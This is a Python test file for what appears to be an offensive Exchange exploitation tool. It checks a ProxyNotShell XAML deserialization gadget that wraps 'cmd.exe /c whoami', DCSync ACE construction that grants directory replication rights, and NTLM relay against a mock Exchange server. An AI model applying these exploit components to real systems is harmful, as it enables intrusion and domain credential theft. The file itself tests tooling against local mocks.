"""Tests for the phase-2 features: relay engine and PSRP gadget."""

from __future__ import annotations

import base64
import uuid

import pytest
import requests

from exdumper.core import UI
from exdumper.exploits.proxynotshell import xaml_loader_argument
from exdumper.ntlm import HttpNtlmAuth
from exdumper.psrp import RawXml, create_pipeline_xml
from exdumper.relay import (
    DS_REPLICATION_GET_CHANGES,
    DS_REPLICATION_GET_CHANGES_ALL,
    ExchangeRelayTarget,
    RelayServer,
    _dcsync_ace,
)

from .mock_exchange import PASSWORD, USER, start_server

# ---------------------------------------------------------------------------
# PSRP XAML loader gadget
# ---------------------------------------------------------------------------


def test_xaml_loader_argument_structure():
    xml = xaml_loader_argument("cmd.exe /c whoami")
    assert xml.startswith('<Obj N="V" RefId="14">')
    assert "System.ServiceProcess.ServiceController" in xml
    assert "System.Exception" in xml
    assert "TargetTypeForDeserialization" in xml
    assert "<![CDATA[" in xml
    assert "ObjectDataProvider" in xml
    assert "whoami" in xml

    start = xml.index("<BA N=\"SerializationData\">") + len('<BA N="SerializationData">')
    end = xml.index("</BA>", start)
    stream = base64.b64decode(xml[start:end])
    assert stream[0] == 0x00  # SerializationHeaderRecord
    assert b"System.UnitySerializationHolder" in stream
    assert b"System.Windows.Markup.XamlReader" in stream


def test_raw_xml_argument_embedding():
    raw = RawXml('<Obj N="V" RefId="14"><S>payload</S></Obj>')
    xml = create_pipeline_xml("Get-Mailbox", [("-Identity", raw)])
    assert '<S N="N">-Identity</S><Obj N="V" RefId="14"><S>payload</S></Obj>' in xml
    assert "Get-Mailbox" in xml


# ---------------------------------------------------------------------------
# DCSync ACE construction
# ---------------------------------------------------------------------------


def test_dcsync_ace_grants_both_replication_rights():
    from impacket.ldap import ldaptypes

    sid = "S-1-5-21-1-2-3-1105"
    base = ldaptypes.SR_SECURITY_DESCRIPTOR()
    base["Revision"] = b"\x01"
    base["Sbz1"] = b"\x00"
    base["Control"] = 0x8004
    base["OwnerSid"] = ldaptypes.LDAP_SID()
    base["OwnerSid"].fromCanonical("S-1-5-32-544")
    base["GroupSid"] = ldaptypes.LDAP_SID()
    base["GroupSid"].fromCanonical("S-1-5-32-544")
    base["Sacl"] = b""
    acl = ldaptypes.ACL()
    acl["AclRevision"] = 2
    acl["Sbz1"] = 0
    acl["Sbz2"] = 0
    acl.aces = []
    base["Dacl"] = acl

    data = base.getData()
    parsed = ldaptypes.SR_SECURITY_DESCRIPTOR(data=data)
    parsed["Dacl"].aces.append(_dcsync_ace(DS_REPLICATION_GET_CHANGES, sid))
    parsed["Dacl"].aces.append(_dcsync_ace(DS_REPLICATION_GET_CHANGES_ALL, sid))
    updated = parsed.getData()

    check = ldaptypes.SR_SECURITY_DESCRIPTOR(data=updated)
    aces = [ace for ace in check["Dacl"].aces if ace["Ace"]["Sid"].formatCanonical() == sid]
    assert len(aces) == 2
    object_types = {ace["Ace"]["ObjectType"] for ace in aces}
    assert uuid.UUID(DS_REPLICATION_GET_CHANGES).bytes_le in object_types
    assert uuid.UUID(DS_REPLICATION_GET_CHANGES_ALL).bytes_le in object_types
    assert all(
        ace["Ace"]["Mask"]["Mask"] == ldaptypes.ACCESS_ALLOWED_OBJECT_ACE.ADS_RIGHT_DS_CONTROL_ACCESS
        for ace in aces
    )


# ---------------------------------------------------------------------------
# HTTP relay, end to end against the mock Exchange
# ---------------------------------------------------------------------------


@pytest.fixture()
def exchange(tmp_path):
    web_root = tmp_path / "webroot"
    web_root.mkdir()
    server, state, url = start_server(str(web_root))
    yield url, state, tmp_path
    server.shutdown()
    server.server_close()


def test_http_relay_handshake(exchange):
    url, state, _tmp = exchange
    target = ExchangeRelayTarget(f"{url}/ews/exchange.asmx")
    ui = UI(json_mode=True)
    server = RelayServer("127.0.0.1:0", target=target, action="none", ui=ui)
    server.start()
    try:
        victim = requests.get(
            f"http://127.0.0.1:{server.bound_port}/",
            auth=HttpNtlmAuth(USER, PASSWORD, "CORP"),
            timeout=20,
        )
        assert victim.status_code == 200, victim.text
        outcome = server.wait(10)
        assert outcome is not None
        assert outcome.success, outcome.error
    finally:
        server.stop()


def test_http_relay_rejects_bad_password(exchange):
    url, _state, _tmp = exchange
    target = ExchangeRelayTarget(f"{url}/ews/exchange.asmx")
    server = RelayServer("127.0.0.1:0", target=target, action="none", ui=UI(json_mode=True))
    server.start()
    try:
        victim = requests.get(
            f"http://127.0.0.1:{server.bound_port}/",
            auth=HttpNtlmAuth(USER, "wrong-password", "CORP"),
            timeout=20,
        )
        assert victim.status_code >= 400
        outcome = server.wait(10)
        assert outcome is not None
        assert not outcome.success
    finally:
        server.stop()


def test_relay_target_factory():
    from exdumper.relay import LdapRelayTarget, build_target

    ldap_target = build_target("ldap://dc.corp.local")
    assert isinstance(ldap_target, LdapRelayTarget)
    http_target = build_target("https://mail.corp.local/ews/exchange.asmx")
    assert isinstance(http_target, ExchangeRelayTarget)
    with pytest.raises(Exception):
        build_target("ftp://nope")


def test_relay_filter_escaping():
    from exdumper.relay import _escape_filter

    assert _escape_filter("a*b(c)") == "a\\2ab\\28c\\29"
    assert _escape_filter("CORP\\svc") == "CORP\\5csvc"
